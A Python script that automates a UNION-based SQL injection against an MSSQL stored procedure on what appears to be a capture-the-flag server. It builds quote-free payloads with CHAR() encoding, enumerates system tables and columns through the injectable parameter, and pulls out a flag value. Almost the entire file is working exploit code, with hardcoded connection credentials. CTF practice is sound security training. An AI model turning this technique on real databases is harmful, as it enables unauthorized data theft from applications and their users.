#!/usr/bin/env python3
import os
import re
import sys
import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10360
USER = "worker"
PASSWORD = "NorthSec2023!"
DB = "god"


def conn():
    return pymssql.connect(server=HOST, port=PORT, user=USER, password=PASSWORD, database=DB, login_timeout=8, timeout=20)


def direct(cur, sql):
    try:
        cur.execute(sql)
        return [tuple(r) for r in cur.fetchall()] if cur.description else []
    except Exception as e:
        return [("ERROR", str(e))]


def union(cur, tail):
    payload = "' UNION SELECT 0," + tail + "--"
    try:
        cur.execute("EXEC [dbo].[UnionSQLi] @username=%s, @password=%s", (payload, "x"))
        rows = []
        while True:
            if cur.description:
                rows.extend(tuple(r) for r in cur.fetchall())
            if not cur.nextset():
                break
        return rows
    except Exception as e:
        return [("ERROR", str(e), "")]


def main():
    marker = os.environ.get("VERIFY_NONCE", "")
    c = conn()
    cur = c.cursor()

    print("NONCE:", marker)
    print("DIRECT UnionSQLiTable:", direct(cur, "SELECT flag_table_name, flag_column_name FROM dbo.UnionSQLiTable"))
    print("DIRECT flags:", direct(cur, "SELECT id, flag FROM dbo.flags WHERE id=2"))

    candidates = []
    meta_rows = direct(cur, "SELECT flag_table_name, flag_column_name FROM dbo.UnionSQLiTable")
    for row in meta_rows:
        if len(row) == 2 and row[0] != "ERROR":
            candidates.append((row[0], row[1]))

    # Fallback: parse the procedure source if the metadata table is not directly readable.
    src_rows = direct(cur, "SELECT OBJECT_DEFINITION(OBJECT_ID('dbo.UnionSQLi'))")
    if src_rows and src_rows[0][0] != "ERROR":
        src = src_rows[0][0] or ""
        for t, col in re.findall(r"CREATE TABLE ([A-Za-z0-9_#]+)\(([A-Za-z0-9_#]+)", src):
            candidates.append((t, col))

    # The direct metadata tables are denied, but the vulnerable dynamic batch has already
    # created the transient flag table before the UNION runs. Filter sys.tables/sys.columns
    # inside that batch and avoid quote literals with CHAR(...), because our input is inside
    # a quoted string in the constructed query.
    acct = "+".join(f"CHAR({ord(c)})" for c in "Accounts")
    table_rows = union(cur, f"name COLLATE SQL_Latin1_General_CP1_CI_AS, name COLLATE SQL_Latin1_General_CP1_CI_AS FROM sys.tables WHERE name <> {acct}")
    print("UNION non-Accounts tables:", table_rows)
    for r in table_rows:
        if len(r) == 3 and r[0] != "ERROR" and r[1]:
            table = r[1]
            # Fetch one column for this exact table, again without string quotes.
            table_expr = "+".join(f"CHAR({ord(c)})" for c in str(table))
            col_rows = union(cur, f"c.name COLLATE SQL_Latin1_General_CP1_CI_AS, c.name COLLATE SQL_Latin1_General_CP1_CI_AS FROM sys.columns c JOIN sys.tables t ON c.object_id=t.object_id WHERE t.name = {table_expr}")
            print(f"UNION columns for {table}:", col_rows)
            for cr in col_rows:
                if len(cr) == 3 and cr[0] != "ERROR" and cr[1]:
                    candidates.append((table, cr[1]))

    # Extra fallback from common metadata names, in case targeted metadata is still denied.
    for t in ["flag", "flags", "UnionSQLiTable"]:
        for col in ["flag", "value", "secret"]:
            candidates.append((t, col))

    seen = set()
    for table, col in candidates:
        key = (str(table), str(col))
        if key in seen:
            continue
        seen.add(key)
        table_q = "[" + str(table).replace("]", "]]") + "]"
        col_q = "[" + str(col).replace("]", "]]") + "]"
        print(f"\nTRY {table}.{col}")
        rows = union(cur, f"CAST({col_q} AS varchar(4000)), CAST({col_q} AS varchar(4000)) FROM {table_q}")
        for row in rows:
            print("ROW:", row)
            for v in row:
                if isinstance(v, str) and v.startswith("FLAG-"):
                    print("FLAG:", v)
                    return
    raise SystemExit("flag not found")


if __name__ == "__main__":
    main()
